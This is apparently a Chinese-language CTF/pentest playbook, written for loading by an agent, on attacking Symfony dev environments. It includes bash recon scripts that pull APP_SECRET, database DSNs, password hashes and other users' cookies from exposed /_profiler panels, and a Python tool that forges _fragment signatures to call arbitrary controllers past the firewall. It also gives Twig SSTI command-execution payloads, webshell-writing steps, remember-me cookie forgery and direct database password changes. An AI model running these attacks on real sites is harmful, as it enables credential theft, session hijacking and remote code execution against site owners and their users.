---
title: Symfony Profiler 与 _fragment 攻击面
categories: ["web"]
topics: ["Symfony", "WebProfiler", "_fragment 签名伪造", "APP_SECRET 复用"]
signals: ["_profiler", "X-Debug-Token", "app_dev.php", "_fragment", "APP_SECRET"]
load_when: 目标出现 Symfony 异常页、X-Debug-Token 响应头，或 /_profiler 可直接访问时
---

# Symfony Profiler 与 _fragment 攻击面

> **适用版本**：Symfony 2.7–7.x；实战重点 3.4 / 4.4 / 5.4 / 6.4 / 7.x（Flex 目录结构）
> **最后更新**：2026-12-06
> **覆盖**：dev 环境识别、profiler token 获取与面板取数、APP_SECRET 复用与签名伪造、_fragment 控制器解析与防火墙绕过、Twig/debug 模式、路由与参数注入、5.x/6.x/7.x 差异
> **参考**：Symfony 官方文档与安全公告、公开的 profiler/_fragment 研究（细节均在正文标注可信度）

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage
第一信号：响应头带 `X-Debug-Token`，或 `GET /_profiler` 返回 WebProfiler 的搜索页 HTML（标题含 "Symfony Profiler"）。第二个信号是异常页脚注 "Symfony Exception" + 绝对路径 `/var/www/.../src/Controller/...`。

5 分钟命令清单（bash，`set -u` 下可直接粘贴）：
```bash
BASE=http://target:8000
curl -sI "$BASE/" | grep -iE 'x-debug-token|x-debug-token-link|x-powered-by|set-cookie'
for p in /_profiler /_profiler/search /_wdt /_fragment /app_dev.php /app_dev.php/_profiler \
         /index.php/_profiler /public/index.php/_profiler; do
  printf '%-26s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code}' "$BASE$p")"
done
curl -s "$BASE/_profiler/search?limit=10" | grep -oE '/_profiler/[A-Za-z0-9]+' | sort -u | head
curl -s "$BASE/app_dev.php" -H 'X-Forwarded-For: 127.0.0.1' -o /dev/null -w '%{http_code}\n'
curl -s "$BASE/" | grep -oiE 'symfony|twig|doctrine|webprofiler' | sort -u
```

| 现象 | 推断 |
| --- | --- |
| 响应头 `X-Debug-Token` / `X-Debug-Token-Link` | `APP_DEBUG=1` 且 WebProfilerBundle 已注册，profiler 正在收集数据（最可靠指纹） |
| `/_profiler` 200 且页面含搜索框 | dev 环境直接暴露，可读历史请求、配置、SQL |
| `/_profiler` 404 但 `/_wdt/xxxxxx` 200 | 工具栏开着、profiler 面板被限制（IP matcher/防火墙） |
| `app_dev.php` 403 且正文 "You are not allowed to access this file" | Symfony 2/3 默认 `app_dev.php` 的 REMOTE_ADDR 白名单，需从 127.0.0.1/::1 访问（SSRF 或本地入口） |
| 异常页出现 `Unable to find template "xxx"` | Twig 模板名可控，优先测 SSTI 而不是 RCE gadget |
| `/_profiler` 200 但 token 链接 404 | token 过期或 profiler 数据目录已清空，改用 `/_profiler/search` 翻页 |

## 核心知识点

### dev 环境与 profiler 的开启条件
- Symfony 2/3：`app/AppKernel.php` 里 `if (in_array($this->getEnvironment(), ['dev','test'], true))` 注册 `WebProfilerBundle`、`DebugBundle`；`app/config/routing_dev.yml` 引入 `_web_profiler`（prefix `/_profiler`、`/_wdt`）。前端控制器是 `web/app_dev.php`。
- Symfony 4+ Flex：`config/bundles.php` 里 WebProfilerBundle 只在 dev/test 出现；路由在 `config/routes/dev/web_profiler.yaml`（5.x 后期与 6.x/7.x 改为 `config/routes/web_profiler.yaml` + `when@dev:` 条件）。
- `framework.profiler` 关键键：`collect`（是否全量收集）、`only_exceptions`（只收异常）、`only_main_requests`（是否忽略子请求）。默认 dev 下全量收集，因此**每一条访问过 profiler 的请求都被落盘**。
- 数据位置：`var/cache/dev/profiler/index.csv` + `var/cache/dev/profiler/{xx}/{token}`；Symfony 2/3 是 `app/cache/dev/profiler/`。这决定了"能否用 LFI 读 profiler 原始数据"这条支线。
- ✅已验证：`X-Debug-Token` 由 `WebDebugToolbarListener` 在响应上注入，只要 profiler 开启且请求走主内核就会带；这是无需访问 `/_profiler` 的判定方式。

### _profiler 的 token、面板与信息价值
- token 通常是 6 位十六进制（旧版）或更长随机串，从 `X-Debug-Token` 直接拿；拿不到就用 `/_profiler/search?limit=20` 枚举历史请求，或 `/_profiler/latest` 看最近一条。
- 面板与收益（按实战价值排序）：
  - `panel=config`：`kernel.secret`（即 `APP_SECRET`）、`DATABASE_URL`、`MAILER_DSN`、路由表、bundle 列表、PHP 版本。**一条命令就能拿到签名密钥**。
  - `panel=db`：Doctrine 的 SQL 与绑定参数，常见泄露 `users.password` 哈希、session 表、remember-me 表。
  - `panel=logger`：异常堆栈（绝对路径）、SQL 慢查询、mailer 实际发出的邮件内容（含密码重置链接）。
  - `panel=request`：完整请求头（`Authorization`、`Cookie`）、`$_GET/$_POST/$_SERVER`，可直接偷别人的会话。
  - `panel=security`：firewall 名、token 类、角色、`User` 实现类，用来判断 `_fragment` 能否绕过。
  - `panel=twig`：模板路径与渲染树，配合 `debug` 找可写模板。
  - `panel=exception`：异常类与文件行号，确定源码绝对路径与 Nginx 文档根。
- 快速过滤：`curl -s "$BASE/_profiler/$TOK?panel=config" | sed 's/<[^>]*>/ /g' | grep -oiE '(secret|password|dsn|url)[^,;<]{0,80}'`。

### APP_SECRET 的用途与签名伪造
- `APP_SECRET` → `kernel.secret` → 容器参数 `kernel.secret`，被 `uri_signer`、remember-me、部分签名 URL 复用。
- `UriSigner::sign()` 的实现（Symfony 5/6 系列）：`hash_hmac($algo, $uri, $secret, true)` → `base64_encode` → `urlencode`，追加 `_hash=`。默认 `$algo = 'sha1'`；6.4 起提示算法可配置，7.x 默认改为 `xxh128`（需 `ext-hash`），**老代码手算签名时先试 sha1，再试 xxh128**（⚠️需按目标版本实测）。
- 历史默认值：Symfony Standard Edition 的 `app/config/parameters.yml.dist` 里 `secret: ThisTokenIsNotSoSecretChangeIt`。CTF 镜像大量直接沿用，先拿它试签一次。
- 其他泄露路径：`.env`/`.env.local`/`.env.dev` 被 Nginx 当静态文件返回；`var/cache/dev/appDevDebugProjectContainer.xml`（编译后的容器 XML，`<argument key="secret">` 里明文，⚠️文件名随版本变化需实测）；`config/secrets/dev/*.key`；Git 泄露。
- ✅已验证用途：签 `_fragment`、伪造 remember-me cookie（`TokenBasedRememberMeServices` 用 secret 对 `class|username|expires|password` 做 HMAC）、验证"签名下载链接"。❌不用于 CSRF：CSRF token 存在 session（`CsrfTokenManager`），别拿 secret 去伪造 CSRF。

### _fragment 渲染机制与防火墙绕过
- 调用链：`FragmentListener::onKernelRequest()`（priority 48）读 `_path` 或 `_controller` → 构造子请求 → `FragmentHandler` → `InlinedFragmentRenderer`/`EsiFragmentRenderer` → `HttpKernel::handle($subRequest, SUB_REQUEST)` → `ControllerResolver` 解析 `_controller`（支持 `Class::method` 与 `service_id::method`）。
- 安全含义（本文件最重要的一条）：`Firewall::onKernelRequest()` 开头就是 `if (!$event->isMainRequest()) { return; }`，因此 `_fragment` 产生的子请求**不经过防火墙与 `access_control`**；`ControllerResolver` 又允许任意可解析的 controller → 未授权调用任意 controller 方法。✅代码级可验证。
- 前置条件：`framework.fragments` 必须启用（`fragments: { path: /_fragment }`，或模板里用了 `render_esi/render_ssi`）。Flex 项目不一定显式开启，⚠️要用 `/_fragment` 返回 404 还是 403 判断：403 `Invalid signature` 说明启用但签名错，404 说明没启用。
- 签名要求：`FragmentListener` 调 `uri_signer->checkRequest($request)`，缺 `_hash` 或 `_hash` 不匹配直接 `AccessDeniedHttpException`。所以**没有 secret 时 `_fragment` 打不动**，第一优先是拿 secret。
- 两种传参形态（都见过，⚠️按目标实测）：
  - `/_fragment?_controller=App\Controller\FooController::bar&_hash=<sig>`
  - `/_fragment?_path=%2Ffoo%3Ftemplate%3D...&_hash=<sig>`（`_path` 会被 `parse_str` 解析成子请求参数）
- 无副作用探针优先选 `Symfony\Bundle\FrameworkBundle\Controller\TemplateController::templateAction`（参数 `template`、`maxAge`），返回渲染结果即证明可调用任意 controller；随后再打应用自己的敏感 controller。

### CVE-2023-46754 与 _fragment 历史 RCE 链
- 2023-11 的 Symfony 安全版本修复了 WebProfilerBundle 相关安全问题，对应公告 CVE-2023-46754（⚠️公告原文细节以 NVD/GHSA 为准；本条只把它当作"profiler 暴露面被官方确认"的信号，不要背具体 patch 行号）。
- 真正可复用的历史脉络（比单条 CVE 更有价值）：
  1. 2019 年前后公开研究指出：`_fragment` 是"签名 URL + 任意 controller"的组合，secret 泄露即可武器化；子请求绕过防火墙这一点在各版本长期存在。
  2. `TemplateController` + 可控模板内容（日志注入、上传、缓存文件）→ Twig SSTI → RCE。Twig 1.x 经典：`{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}`；Twig 2/3 无 sandbox 时：`{{['id']|map('system')|join}}`。
  3. profiler 数据目录可读（LFI）时，直接读 `var/cache/dev/profiler/**` 拿别人的 token/请求体，等于白拿凭据，比 RCE 更稳。
  4. `_controller` 指向应用内 `exec/system` 包装的 controller（CTF 作者常留 `DebugController::ping`、`FileController::read`）是最短路径。
- 结论：把 CVE 编号当检索入口，把"secret + `_fragment` + 子请求免鉴权"当主武器。

### Twig debug、路由参数注入与版本差异
- `APP_DEBUG=1` → `twig.debug: true`：模板不缓存、异常页显示模板名与绝对路径、`dump()` 可用（`Twig\Extension\DebugExtension`）。异常页的 `Unable to find template "X"` 是最直接的 SSTI 入口提示。
- 路由信息：`panel=router` 或异常页的 `_route`/`_route_params`，可以拿到内部路由名和必填参数，`_fragment` 调用时照抄参数名即可。
- 参数注入面：controller 把 request 参数透传给 `render()`/`include`/`file_get_contents`/`unserialize` 时，`_fragment` 可绕过路由约束直接喂参数（因为不走 routing 的 requirements 校验）。
- 版本差异表：

| 版本 | profiler 路由文件 | 前端控制器 | 备注 |
| --- | --- | --- | --- |
| 2.7 / 3.4 | `app/config/routing_dev.yml` | `web/app_dev.php` | REMOTE_ADDR 白名单，默认 secret 常见 |
| 4.4 | `config/routes/dev/web_profiler.yaml` | `public/index.php` | Flex 结构，`/_profiler` 面板改版 |
| 5.4 | `config/routes/dev/web_profiler.yaml` | `public/index.php` | `framework.profiler` 键最全 |
| 6.4 | `config/routes/web_profiler.yaml` + `when@dev` | `public/index.php` | `UriSigner` 算法可配、面板 UI 再改 |
| 7.x | 同上 | `public/index.php` | `UriSigner` 默认 `xxh128`，手算签名要换算法 |

## 攻击链与解题流程

### Step 1 确认框架与环境
**目的**：确认是 Symfony、哪个大版本、dev 还是 prod。
**命令**：
```bash
curl -sI "$BASE/" | grep -iE 'x-debug-token|x-powered-by'
curl -s -o /dev/null -w '%{http_code}\n' "$BASE/app_dev.php"
curl -s "$BASE/" | grep -oiE 'symfony|webprofiler|doctrine'
```
**前提**：目标可外联。
**失败分支**：无 `X-Debug-Token` → 试 `/_profiler`、`/_wdt/abc123`、`/index.php/_profiler`；都 404 则转异常页触发（`/index.php?foo[]=1`、非法路由、超长路径）看是否回显 stack trace。

### Step 2 取 token 与面板
**目的**：拿到可读的 profiler 记录，先做只读情报。
**命令**：
```bash
TOK=$(curl -sI "$BASE/" | tr -d '\r' | awk -F': ' 'tolower($1)=="x-debug-token"{print $2}')
curl -s "$BASE/_profiler/search?limit=50" | grep -oE '/_profiler/[A-Za-z0-9]+' | sort -u
curl -s "$BASE/_profiler/$TOK?panel=config" | sed 's/<[^>]*>/ /g' | grep -iE 'secret|database_url|mailer'
```
**前提**：`/_profiler` 可访问（200）。
**失败分支**：token 抓不到 → 用 `search` 翻历史；`search` 也空 → profiler 只收异常（`only_exceptions: true`），先制造一个 500/异常再抓。

### Step 3 提取 secret、DSN、路由
**目的**：把配置面板变成攻击面清单。
**命令**：
```bash
for p in config request logger security; do
  curl -s "$BASE/_profiler/$TOK?panel=$p" | sed 's/<[^>]*>/ /g' | grep -oiE '(APP_SECRET|secret|DATABASE_URL|MAILER_DSN|password)[^,;<]{0,100}'
done
```
**前提**：Step 2 成功。
**失败分支**：面板被 `only_main_requests`/matcher 限制 → 改从异常页、`.env`、容器 XML、Git 泄露拿 secret；DSN 拿不到就先用 request 面板偷 cookie 冒充管理员。

### Step 4 用 secret 签 `_fragment` 并验证免鉴权
**目的**：证明"任意 controller + 绕过防火墙"，但先不触发破坏性操作。
**命令**：
```bash
php -r '$u=$argv[1];$s=$argv[2];echo $u.(strpos($u,"?")===false?"?":"&")."_hash=".urlencode(base64_encode(hash_hmac("sha1",$u,$s,true)));' \
  '/_fragment?_controller=Symfony\Bundle\FrameworkBundle\Controller\TemplateController::templateAction&template=@App/index.html.twig' "$SECRET"
```
**前提**：有 secret、`framework.fragments` 启用。
**失败分支**：403 `Invalid signature` → 算法不是 sha1（试 `xxh128`）或 URI 需绝对地址；404 → fragments 未启用，转 Twig SSTI/异常页方向。

### Step 5 升级为 RCE 或横向
**目的**：拿到命令执行或管理员会话。
**命令**：优先无副作用读文件（`FileController::read`），再 SSTI（`{{['id']|map('system')|join}}`），最后才写 webshell（`var/cache/dev/twig` 或日志注入）。
**前提**：Step 4 打通。
**失败分支**：无可调用 gadget → 用 `panel=request` 里的管理员 Cookie 直接进后台；后台有 Twig 编辑/主题上传则改写模板 getshell；后台无则找 Doctrine DSN 直连数据库改密码。

## 常见变体与绕过

- **profiler 限 IP**：`framework.profiler` 无原生 IP 限制，但 Nginx `allow/deny`、`security.access_control` 会挡。依次试 `X-Forwarded-For: 127.0.0.1`、`X-Real-IP`、`Forwarded: for=127.0.0.1`（需 `trusted_proxies` 配置才生效，⚠️需实测）、IPv6 `::1`、以及 `/_wdt/{token}` 这条不带路由守卫的旁路。
- **路径前缀差异**：`/_profiler` vs `/app_dev.php/_profiler` vs `/index.php/_profiler` vs `/public/index.php/_profiler`；老项目可能只有 `web/app_dev.php`，`web/` 是文档根。
- **profiler 数据目录 LFI**：拿到任意文件读后直接读 `var/cache/dev/profiler/**`（`index.csv` 给 token 列表），比打面板更快；若是 PHP 包含型 LFI，用 PHP filter chain 打 RCE。
- **无 profiler 但 `APP_DEBUG=1`**：异常页会回显模板名/绝对路径，配合上传或日志注入做 Twig SSTI；`_profiler` 关闭时这条是主要路线。
- **secret 已知但签名算法不明**：先按 `base64(raw_hmac)` + `urlencode` 试 sha1，再试 `hash_hmac` 后 `urlencode` 不 base64（旧实现），最后用 `bin2hex`；7.x 需装 `xxhash` 用 `xxh128`。
- **`_fragment` 参数写法**：`_path` 要二次 URL 编码；`_controller` 里的反斜杠要编码成 `%5C`；`_hash` 覆盖的是**未编码**的原始 URI 字符串，签名与请求编码不一致是最常见的 403 原因。
- **应用层 gadget**：CTF 镜像常在 `src/Controller/DebugController.php` 留 `ping`/`exec`/`readfile`，`grep` 不到源码时用 `panel=router` 找可疑路由名。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本/说明 | 用途 |
| --- | --- | --- |
| curl | ≥7.68，支持 `-w` | 探测与面板抓取 |
| php-cli | 8.x（与目标同大版本更佳） | 复算 `UriSigner` 签名 |
| python3 + requests | 3.10+ / 2.31+ | 批量面板与 fragment 调用 |
| jq | 1.6 | 解析 JSON 面板/接口 |
| ffuf | 2.x | 后台/路由爆破（词表来自 router 面板） |
| hashcat | 6.x（`-m 3200` bcrypt / `-m 16500` JWT） | 哈希与 cookie 破解 |

### 模板 1：profiler 侦察一条龙
```bash
#!/usr/bin/env bash
# symfony-prof.sh <base_url>
set -u
BASE="${1:?usage: $0 https://target}"
req() { curl -sk --max-time 10 -A 'Mozilla/5.0' "$@"; }

echo '== headers =='
req -D - -o /dev/null "$BASE/" | grep -iE '^(x-debug-token|x-debug-token-link|x-powered-by):' || true

echo '== paths =='
for p in /_profiler /_profiler/search /_wdt /app_dev.php /app_dev.php/_profiler; do
  printf '%-26s %s\n' "$p" "$(req -o /dev/null -w '%{http_code}' "$BASE$p")"
done

TOK="$(req -D - -o /dev/null "$BASE/" | tr -d '\r' | awk -F': ' 'tolower($1)=="x-debug-token"{print $2}')"
if [ -z "${TOK:-}" ]; then
  TOK="$(req "$BASE/_profiler/search?limit=5" | grep -oE '/_profiler/[A-Za-z0-9]+' | head -n1 | awk -F/ '{print $NF}')"
fi
echo "== token: ${TOK:-<none>} =="
[ -z "${TOK:-}" ] && exit 0

for panel in config request security db logger; do
  echo "--- $panel"
  req "$BASE/_profiler/$TOK?panel=$panel" \
    | sed -e 's/<[^>]*>/ /g' -e 's/&quot;/"/g' \
    | grep -oiE '(APP_SECRET|kernel\.secret|DATABASE_URL|MAILER_DSN|password|secret)[^,;<]{0,120}' \
    | sort -u | head -n 30
done
```

### 模板 2：签名 `_fragment` 并探针
```python
#!/usr/bin/env python3
"""fragment.py BASE SECRET CONTROLLER [algo]"""
import base64, hashlib, hmac, sys, urllib.parse
import requests

def sign(uri: str, secret: str, algo: str = "sha1") -> str:
    digest = hmac.new(secret.encode(), uri.encode(), getattr(hashlib, algo)).digest()
    sep = "&" if "?" in uri else "?"
    return f"{uri}{sep}_hash={urllib.parse.quote_plus(base64.b64encode(digest))}"

def build(base: str, secret: str, controller: str, params: dict, algo: str = "sha1") -> str:
    q = {"_controller": controller, **params}
    path = "/_fragment?" + urllib.parse.urlencode(q)
    return base.rstrip("/") + sign(path, secret, algo)

if __name__ == "__main__":
    base, secret, ctrl = sys.argv[1], sys.argv[2], sys.argv[3]
    algo = sys.argv[4] if len(sys.argv) > 4 else "sha1"
    url = build(base, secret, ctrl, {"template": "@App/index.html.twig"}, algo)
    print(url)
    r = requests.get(url, timeout=10, verify=False)
    print(r.status_code, len(r.content))
    print(r.text[:600])
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 `X-Debug-Token` 当成 RCE 入口 | 拿到 token 后直接以为能执行命令 | 先对比 `/_profiler/{token}?panel=config` 是否 200；token 只代表记录存在 |
| 用 secret 签了编码后的 URI | `AccessDeniedHttpException: Invalid signature` | 签名覆盖原始未编码串，请求再编码；本地用 `UriSigner` 复现比对 |
| 假设 `_fragment` 必定可用 | 404 | 查 `framework.fragments`；403 才是"启用但签名错" |
| 误以为 CSRF token 可用 secret 伪造 | 伪造失败 | CSRF 存 session；只有 `UriSigner`/remember-me 用 secret |
| 忘记 `_fragment` 子请求绕过防火墙 | 直接请求 controller 被 401/403，就放弃 | 对比"直接访问"与"经 `_fragment`"两次响应码 |
| profiler 只收异常导致面板空 | `/_profiler/search` 返回空列表 | 先打一个 500（非法参数/不存在路由），再抓 token |

## 进阶方向

- PHP filter chain：profiler 数据目录可读 + `include` 型 LFI 时，构造 `php://filter/convert.iconv...` 链直接 RCE，不依赖可写目录。
- remember-me 伪造：`APP_SECRET` + 已知用户密码哈希 → 构造 `REMEMBERME` cookie，绕过登录直接进后台（需 `security.firewalls.*.remember_me` 开启）。
- Doctrine DSN 直连：MySQL 暴露 3306 时改 `users.password`/`session` 表；PostgreSQL 有 `COPY ... PROGRAM`。
- ESI/SSI 变体：`render_esi` 的 `_fragment` 由 `EsiFragmentRenderer` 处理，反向代理缓存投毒可放大。
- 缓存投毒：dev 环境模板不缓存，但 `var/cache/dev/twig` 编译产物可写时，投毒 `*.php` 模板缓存是稳定 RCE 路径。

## 参考来源

1. WebProfilerBundle 官方文档 — https://symfony.com/doc/current/bundles/WebProfilerBundle.html（访问于 2026-12-06）
2. FrameworkBundle 配置参考（profiler/fragments/secret） — https://symfony.com/doc/current/reference/configuration/framework.html（访问于 2026-12-06）
3. Symfony 安全公告列表 — https://symfony.com/security（访问于 2026-12-06）
4. GitHub Advisory Database（Symfony） — https://github.com/advisories?query=symfony（访问于 2026-12-06）
5. HttpKernel 组件文档（FragmentListener/UriSigner） — https://symfony.com/doc/current/components/http_kernel.html（访问于 2026-12-06）
6. Symfony 模板与 fragment 渲染 — https://symfony.com/doc/current/templates.html（访问于 2026-12-06）
7. Twig 官方文档（sandbox/扩展） — https://twig.symfony.com/doc/3.x/（访问于 2026-12-06）
8. PHP `unserialize` 手册 — https://www.php.net/manual/en/function.unserialize.php（访问于 2026-12-06）
9. PayloadsAllTheThings — https://github.com/swisskyrepo/PayloadsAllTheThings（访问于 2026-12-06）
